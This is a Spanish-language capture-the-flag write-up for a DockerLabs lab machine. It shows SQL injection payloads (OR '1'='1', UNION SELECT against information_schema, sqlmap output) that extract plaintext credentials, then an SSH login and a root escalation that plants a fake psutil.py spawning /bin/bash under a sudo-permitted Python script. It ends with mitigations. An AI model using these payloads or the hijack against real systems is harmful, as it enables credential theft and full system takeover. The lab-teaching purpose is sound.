# UserSearch — DockerLabs Writeup

**Platform:** DockerLabs | **Difficulty:** mid | **Target IP:** 172.18.0.2

## Descripcion

Laboratorio para practicar inyección SQL en un buscador de usuarios y escalada de privilegios abusando de Python.

## Attack chain

**Nmap → Enumeración web → SQL Injection → Extracción de credenciales → Acceso SSH → Sudo NOPASSWD → Python Library Hijacking → Root**

## 1. Reconocimiento

Se inicia el reconocimiento con un escaneo completo de puertos usando `nmap`:

```bash
┌──(mariano㉿Kaotic)-[~/Downloads/dockerlabs-machines/03-medio/usersearch]
└─$ nmap -sV -sC -p- 172.18.0.2
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-28 19:56 -0300
Nmap scan report for 172.18.0.2
Host is up (0.000012s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.2p1 Debian 2+deb12u2 (protocol 2.0)
| ssh-hostkey:
|   256 ea:6b:ef:51:9c:00:c4:d4:24:17:90:be:6d:0a:26:79 (ECDSA)
|_  256 62:97:b5:91:0c:b0:8f:06:bd:ad:e3:d5:14:3d:f1:74 (ED25519)
80/tcp open  http    Apache httpd 2.4.59 ((Debian))
|_http-server-header: Apache/2.4.59 (Debian)
|_http-title: User Search
MAC Address: C2:F7:66:AA:7D:4B (Unknown)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Se identifican dos servicios abiertos:

- **22/tcp** — SSH (OpenSSH 9.2p1 sobre Debian)
- **80/tcp** — HTTP (Apache 2.4.59 sobre Debian)

Se complementa con `whatweb` para confirmar tecnologías del servidor web:

```bash
┌──(mariano㉿Kaotic)-[~/Downloads/dockerlabs-machines/03-medio/usersearch]
└─$ whatweb 172.18.0.2
http://172.18.0.2 [200 OK] Apache[2.4.59], Country[RESERVED][ZZ], HTML5, HTTPServer[Debian Linux][Apache/2.4.59 (Debian)], IP[172.18.0.2], Title[User Search]
```

## 2. Enumeración web

Al acceder a `http://172.18.0.2/` se encuentra una página llamada **"User Search"**, con un formulario de búsqueda por nombre de usuario:

![pagina](./images/pagina.png)

```html
<form action="" method="get">
    <label for="user">Find User:</label>
    <input type="text" id="user" name="user" placeholder="Enter username">
    <button type="submit">Find</button>
</form>
```

El formulario usa método **GET**, con el parámetro `user`, enviado a la misma página. Esto significa que cualquier búsqueda queda reflejada en la URL (`?user=valor`), lo que facilita probar payloads directamente desde el navegador o con `curl`.

Una búsqueda normal como `admin` devuelve:

![pagina](./images/admin.png)

Esto confirma que el backend consulta una base de datos y devuelve usuario y contraseña en texto plano cuando el usuario existe.

## 3. Explotación — Inyección SQL

### 3.1 Confirmación de la vulnerabilidad

Se prueba romper la sintaxis SQL con una comilla simple:

```
http://172.18.0.2/?user=admin'
```

![pagina](./images/admiin.png)

Resultado: la página deja de devolver el resultado de `admin` (la consulta se rompe), confirmando que el input se concatena directamente en la query sin sanitizar.

Se confirma además comentando el resto de la consulta:

```
http://172.18.0.2/?user=admin'-- -

```
![pagina](./images/admin1.png)

Resultado: `Username: admin - Password: adminpassword` (igual que sin inyección), ya que `-- -` comenta cualquier resto de la query original.

### 3.2 Bypass de autenticación / extracción masiva

```
http://172.18.0.2/?user=admin' OR '1'='1
```
![pagina](./images/admin2.png)

Resultado:

```
Username: admin - Password: adminpassword
Username: user1 - Password: user1password
Username: kvzlx - Password: kvzlxpassword
```

La condición `'1'='1'` es siempre verdadera, por lo que el `WHERE` deja de filtrar y se listan **todos** los usuarios de la tabla.

### 3.3 Determinación del número de columnas

Se utiliza `ORDER BY` incrementalmente:

```
admin' ORDER BY 1-- -   → OK
admin' ORDER BY 2-- -   → OK
admin' ORDER BY 3-- -   → OK
admin' ORDER BY 4-- -   → sin resultado (rompe)
```

Se confirma que la consulta original selecciona **3 columnas**.

### 3.4 UNION SELECT y mapeo de columnas reflejadas

```
admin' UNION SELECT 1,2,3-- -
```
![pagina](./images/admin3.png)

Resultado:

```
Username: admin - Password: adminpassword
Username: 2 - Password: 3
```

Se determina que la **columna 2** corresponde a `Username` y la **columna 3** a `Password` en la salida. La columna 1 no se refleja (probablemente un ID interno).

### 3.5 Enumeración del motor de base de datos y tablas

Al probar `sqlite_master` sin resultado, se prueba con `information_schema` (propio de MySQL/MariaDB):

```
admin' UNION SELECT 1,table_name,3 FROM information_schema.tables-- -
```

Se listan numerosas tablas de sistema de MySQL/MariaDB, confirmando el motor de base de datos, y entre ellas aparece una tabla propia de la aplicación: **`users`**.

Se filtra por la base de datos activa:

```
admin' UNION SELECT 1,table_name,3 FROM information_schema.tables WHERE table_schema=database()-- -
```
![pagina](./images/admin4.png)


Resultado:

```
Username: admin - Password: adminpassword
Username: users - Password: 3
```

Confirmado: la única tabla de la aplicación es `users`.

### 3.6 Enumeración de columnas de la tabla `users`

```
admin' UNION SELECT 1,column_name,3 FROM information_schema.columns WHERE table_name='users'-- -
```

![pagina](./images/admin5.png)


Resultado:

```
Username: admin - Password: adminpassword
Username: id - Password: 3
Username: username - Password: 3
Username: password - Password: 3
```

La tabla `users` contiene las columnas `id`, `username` y `password`.

### 3.7 Verificación con sqlmap

Se valida el hallazgo manual con `sqlmap`:

```bash
┌──(mariano㉿Kaotic)-[~/Downloads/dockerlabs-machines/03-medio/usersearch]
└─$ sqlmap -u "http://172.18.0.2/?user=admin" --dbs
...
sqlmap identified the following injection point(s) with a total of 70 HTTP(s) requests:
---
Parameter: user (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: user=admin' AND 3048=3048 AND 'HLuG'='HLuG

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: user=admin' AND (SELECT 7031 FROM (SELECT(!SLEEP(5)))aNFM) AND 'XyNZ'='XyNZ

    Type: UNION query
    Title: Generic UNION query (NULL) - 3 columns
    Payload: user=admin' UNION ALL SELECT NULL,CONCAT(...),NULL-- -
---
back-end DBMS: MySQL >= 5.0.12 (MariaDB fork)

available databases [2]:
[*] information_schema
[*] testdb
```

`sqlmap` confirma la inyección (boolean-based, time-based y UNION-based) y el nombre de la base de datos de la aplicación: **`testdb`**.

## 4. Acceso inicial — SSH

Con las credenciales extraídas por SQLi, se prueba acceso SSH con el usuario `kvzlx` (identificado como el más "particular" de los tres):

```bash
┌──(mariano㉿Kaotic)-[~/Downloads/dockerlabs-machines/03-medio/usersearch]
└─$ ssh kvzlx@172.18.0.2
...
kvzlx@172.18.0.2's password:
kvzlx@075f8aa447fa:~$
```

Acceso exitoso. Se enumera el contenido del home del usuario:

```bash
kvzlx@075f8aa447fa:~$ ls
hi.txt  system_info.py
```

`hi.txt` resulta ser un banner informativo del autor de la máquina (sin valor técnico). `system_info.py` es un script Python relevante:

```python
import psutil


def print_virtual_memory():
    vm = psutil.virtual_memory()
    print(f"Total: {vm.total} Available: {vm.available}")


if __name__ == "__main__":
    print_virtual_memory()
```
## 5. Escalada de privilegios

### 5.1 Enumeración de permisos sudo

```bash
kvzlx@075f8aa447fa:~$ sudo -l
Matching Defaults entries for kvzlx on 075f8aa447fa:
    env_reset, mail_badpass, secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin, use_pty

User kvzlx may run the following commands on 075f8aa447fa:
    (ALL) NOPASSWD: /usr/bin/python3 /home/kvzlx/system_info.py
```

El usuario `kvzlx` puede ejecutar `python3 /home/kvzlx/system_info.py` como **root**, sin contraseña.

### 5.2 Análisis de permisos del script

```bash
kvzlx@075f8aa447fa:~$ ls -la system_info.py
-rwxr-xr-x 1 root root 191 May 29  2024 system_info.py
```

El archivo pertenece a `root:root` y **no es editable** por `kvzlx` (solo lectura/ejecución). Se descarta la opción de modificar el script directamente.

### 5.3 Python library hijacking

Como `kvzlx` es propietario de su propio directorio home (`/home/kvzlx`), y Python antepone el directorio del script ejecutado a las rutas de búsqueda de módulos (`sys.path`), es posible colocar un módulo falso que se cargue en lugar del real `psutil`.

Se crea un archivo `psutil.py` malicioso en el home del usuario:

```bash
kvzlx@075f8aa447fa:~$ echo 'import os
os.system("/bin/bash")' > /home/kvzlx/psutil.py
```

Se ejecuta el script autorizado vía `sudo`:

```bash
kvzlx@075f8aa447fa:~$ sudo /usr/bin/python3 /home/kvzlx/system_info.py
root@075f8aa447fa:/home/kvzlx# id
uid=0(root) gid=0(root) groups=0(root)
root@075f8aa447fa:/home/kvzlx# whoami
root
```

Al ejecutar `system_info.py`, la instrucción `import psutil` resuelve primero el módulo falso ubicado en el mismo directorio del script (antes que el `psutil` real instalado en el sistema), ejecutando el código malicioso con privilegios de **root**.

# Conclusión

A partir del escaneo inicial con **Nmap**, se identificaron los servicios SSH y HTTP. Durante la enumeración web, se descubrió una vulnerabilidad de **SQL Injection** en el buscador de usuarios, que permitió extraer credenciales de la base de datos y obtener acceso inicial mediante SSH con el usuario `kvzlx`.

Posteriormente, mediante la enumeración de permisos **sudo**, se identificó la posibilidad de ejecutar un script Python como root sin contraseña. Abusando de **Python Library Hijacking**, se reemplazó el módulo `psutil` por uno malicioso, consiguiendo ejecutar comandos con privilegios de root y comprometer completamente el sistema.

En conclusión, esta máquina combina una vulnerabilidad de inyección SQL con una escalada de privilegios mediante manipulación de módulos Python, demostrando cómo una aplicación web vulnerable puede convertirse en el punto de entrada para comprometer completamente un sistema.

| Vulnerabilidad / Técnica | Impacto | Mitigación |
|---|---|---|
| **SQL Injection** | Permite extraer información y credenciales de la base de datos. | Utilizar consultas preparadas y parámetros parametrizados. |
| **Credenciales almacenadas en texto plano** | Facilita la obtención y reutilización de contraseñas de los usuarios. | Almacenar contraseñas mediante algoritmos de hashing seguros. |
| **Permisos sudo NOPASSWD sobre Python** | Permiten ejecutar scripts con privilegios de root sin autenticación adicional. | Restringir los permisos sudo a comandos estrictamente necesarios. |
| **Python Library Hijacking** | Permite ejecutar código arbitrario como root mediante la carga de módulos manipulados. | Proteger las rutas de importación y evitar que usuarios sin privilegios puedan modificar módulos cargados por scripts privilegiados. |

## Recomendaciones generales

- Utilizar consultas preparadas para prevenir ataques de inyección SQL.
- Evitar almacenar contraseñas en texto plano y aplicar mecanismos seguros de hashing.
- Auditar periódicamente las configuraciones de `sudoers` y los permisos asignados a cada usuario.
- Evitar ejecutar scripts privilegiados que carguen módulos desde directorios modificables por usuarios sin privilegios.
- Aplicar el principio de mínimo privilegio para reducir las posibilidades de escalada de privilegios.




